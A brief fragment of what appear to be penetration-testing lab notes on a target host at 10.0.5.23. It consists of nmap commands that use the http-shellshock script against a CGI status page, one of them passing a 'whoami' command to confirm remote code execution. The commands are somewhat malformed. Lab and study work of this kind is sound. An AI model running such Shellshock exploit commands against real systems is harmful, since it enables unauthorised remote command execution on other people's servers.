
Host discovery 
```
```

Navigated to the host 10.0.5.23 noticed that it brings link to Server Stat

```
sudo nmap -sV 80 --script http-shellshock -script-args uri=/cgi-bin/status 10.0.5.23
```

```
sudo nmap -sV 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami
```